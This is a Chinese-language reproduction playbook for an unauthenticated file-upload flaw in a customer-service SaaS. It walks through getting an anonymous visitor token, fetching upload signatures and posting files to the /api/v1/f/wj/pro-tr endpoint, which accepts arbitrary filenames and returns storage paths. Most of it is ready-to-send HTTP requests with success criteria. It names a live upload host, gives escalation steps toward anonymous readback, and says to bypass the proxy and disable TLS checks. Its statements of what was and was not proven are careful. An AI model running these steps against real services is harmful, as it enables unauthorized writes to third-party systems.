# OCS 客服 SaaS 访客端上传叶 /api/v1/f/wj/pro-tr：零凭据受理 multipart 并回吐服务端存储路径

## 前置
- 目标是 OCS 系在线客服 SaaS（访客端路由形如 `/api/v1/v/{init,oss/sign,oss/pro-sn,...}`，上传叶形如 `/api/v1/f/wj/{tr,pro-tr}`）。
- **零账号零凭据**。唯一身份材料是站点前端 bundle / `init` 调用里硬编码的**公开访客 key**（32 位 hex，随站点轮换，必须现取，不要抄历史值）。
- 换到的是**匿名访客会话 token（tk）**，它只用于调签发接口与 `x-v-token` 头，**不参与上传叶鉴权**。
- 必须直连：`requests.Session().trust_env=False` + `verify=False`，或 `curl --noproxy '*'`。平台 mitm 代理对该族 host 常 SSL EOF → 全阴性假结论。

## 1) 取匿名访客会话
```
POST https://<api-host>/api/v1/v/init?key=<公开访客key>
Content-Type: application/json; charset=UTF-8
Origin: https://<前端域>

{"cid":"<公开访客key>"}
```
判据：`200`，`data.cp.id` 与 `data.cst.cid` 为同一数字租户号（下称 `cid`），`data.vid` 为雪花 ID，`data.tk` 为 32 位 hex，`data.fs` 形如 `s3pro`（决定走哪条签发通道）。

## 2) 零凭据取上传签名（sn/et）
```
GET https://<api-host>/api/v1/v/oss/sign?cid=<cid>
x-v-token: <tk>
```
→ `200` `{"code":200,"data":{"cid":"<cid>","dir":"c-chat","et":"<毫秒时间戳>","og":1,"sn":"<hex>","ul":"<ul-host>","ulw":["<ul-host2>","<ul-host3>"]},"msg":"操作成功"}`

s3pro 生产主路径同理，且**返回另一个 ul 宿主**：
```
GET https://<api-host>/api/v1/v/oss/pro-sn?cid=<cid>
x-v-token: <tk>
```
→ `ul` 与 `oss/sign` 的 `ul` 完全不同（本实例分别是 `zgtizhrzj.*.in` 与 `grhccsprvbubaoxn.com`）⇒ 回读必须打**签名里给的 ul**，不能猜。

注意：**签发只在 API 主机可用**，`ul` 主机不服务 `/api/v1/v/*`。

## 3) 基线：兄弟叶 /tr 在同一签名同一报文下恒失败（证明是实现差异，不是签名/报文问题）
```
POST https://<ul-host>/api/v1/f/wj/tr
Content-Type: multipart/form-data; charset=UTF-8; boundary=<auto>
sign: <sn>
expTime: <et>
If-None-Match: *

--boundary
Content-Disposition: form-data; name="file"; filename="probe.png"
Content-Type: image/png

<70B 合法 1x1 PNG>
--boundary--
form 字段：cid=<cid>&dir=c-chat&og=1&fn=probe.png&fg=0
```
→ `200` / **49B** `{"code":500,"message":"操作失败","data":null}`

## 4) 决定性写入：只换 path 到 /pro-tr
同上报文，仅把 path 换成 `/api/v1/f/wj/pro-tr`：
→ `200` / **113B**
```json
{"code":200,"message":"操作成功","data":{
  "url":"/ichat/<服务端当日日期YYYYMMDD>/probe.png",
  "name":"probe.png"}}
```
判据三件套（缺一不可）：
1. `code:200` 且报文从 `49B` 跃迁到 `113B`（同一签名、同一 multipart、同一 host，**只换了 path**）；
2. `url` 里的日期目录是**服务端当日日期**，客户端无法传（`dir` 固定 `c-chat`，`fn` 只影响末段）⇒ 服务端真实构造了存储键，不是模板桩；
3. `name` 逐字回显客户端 `fn` ⇒ 键的末段客户端可控（任意文件名写入）。

`filename` 与表单 `fn` 建议保持一致；本轮只证 `.png` 被受理。

## 5) 叶存在性正/负对照（排除网关通配与过滤器伪影）
| 请求 | 响应 | 读法 |
|---|---|---|
| `GET .../api/v1/f/wj/pro-tr` | `200` / 71B `{"code":500,"message":"Request method 'GET' not supported"}` | 该 path **已注册为 POST handler** |
| `GET .../api/v1/f/wj/<随机action>` | `404` / 38B `{"code":404,"message":"sign is empty"}` | 未知 action 先被 sign 过滤器拦，与已注册叶体积可分 |
| `POST .../api/v1/f/wj/pro-tr%20`（前端字面量尾随空格的编码形态） | `404` / 105B `{"status":404,"error":"Not Found","path":"..."}` | 前端源码里的尾随空格是**笔误**，真实注册路由不带空格 |
| 兄弟叶 `/tr` 同签名 | `200` / 49B `code:500` | 对照基线，说明 `/pro-tr` 是**第二套上传实现** |

## 6) 回读：本轮未取得，别当成功（如实边界）
- `GET https://<ul-host>/ichat/<date>/<name>` → `ConnectionError: RemoteDisconnected`（零字节关闭）；同主机 `GET /`、`HEAD /` 亦零字节关闭。
- 该 `ul` vhost 只服务 `/api/v1/f/*` 一个前缀，对象静态路径不在其路由内。
- `ulw` 里的兄弟域泛解析 A 记录可达但同路径不通；根域无 A 记录；品牌前端域同路径 404（nginx）。
- **下一步优先验证**：改用 `fs=s3pro` 那条签名（`oss/pro-sn`，`ul=grhccsprvbubaoxn.com`）重新上传，再回读 `https://<s3pro-ul>/ichat/<date>/<name>`。这条路本轮 0 发未验证。

## 7) 判死边界（不要越界宣称）
- 已坐实：**零凭据 + 任意文件名的受理与落盘路径回吐**（服务端真实生成日期目录）。
- **未**坐实：对象匿名可读（回读全失败）、脚本/HTML 被执行（只投 1 个 70B PNG，未投主动载荷）、`/pro-tr` 的后缀黑名单矩阵（`.pdf/.txt/.zip/无后缀/ctype 错配` 均未做）。
- 影响上限按「任意文件名写入 + 可能匿名可读」定 medium；回读闭环前不要写 high/critical。

## 失败时的常见原因
- `ConnectionError / SSL EOF`：走了平台采集代理。用 `trust_env=False` + `verify=False` 直连。
- `404 {"code":404,"message":"sign is empty"}`：path 写错（打到不存在的 action），或被尾随空格/编码变体带偏。
- `200/49B code:500`：你在打 `/tr`。改成 `/pro-tr`。
- `200` 但 `data.url` 的日期或键名与预期不符：先确认 `ul` 是本次 `oss/sign` 响应里给的那个宿主。
- 回读 `RemoteDisconnected`：不是漏洞不成立，是该 `ul` vhost 不服务静态对象；按第 6 节换 s3pro 的 ul 再试。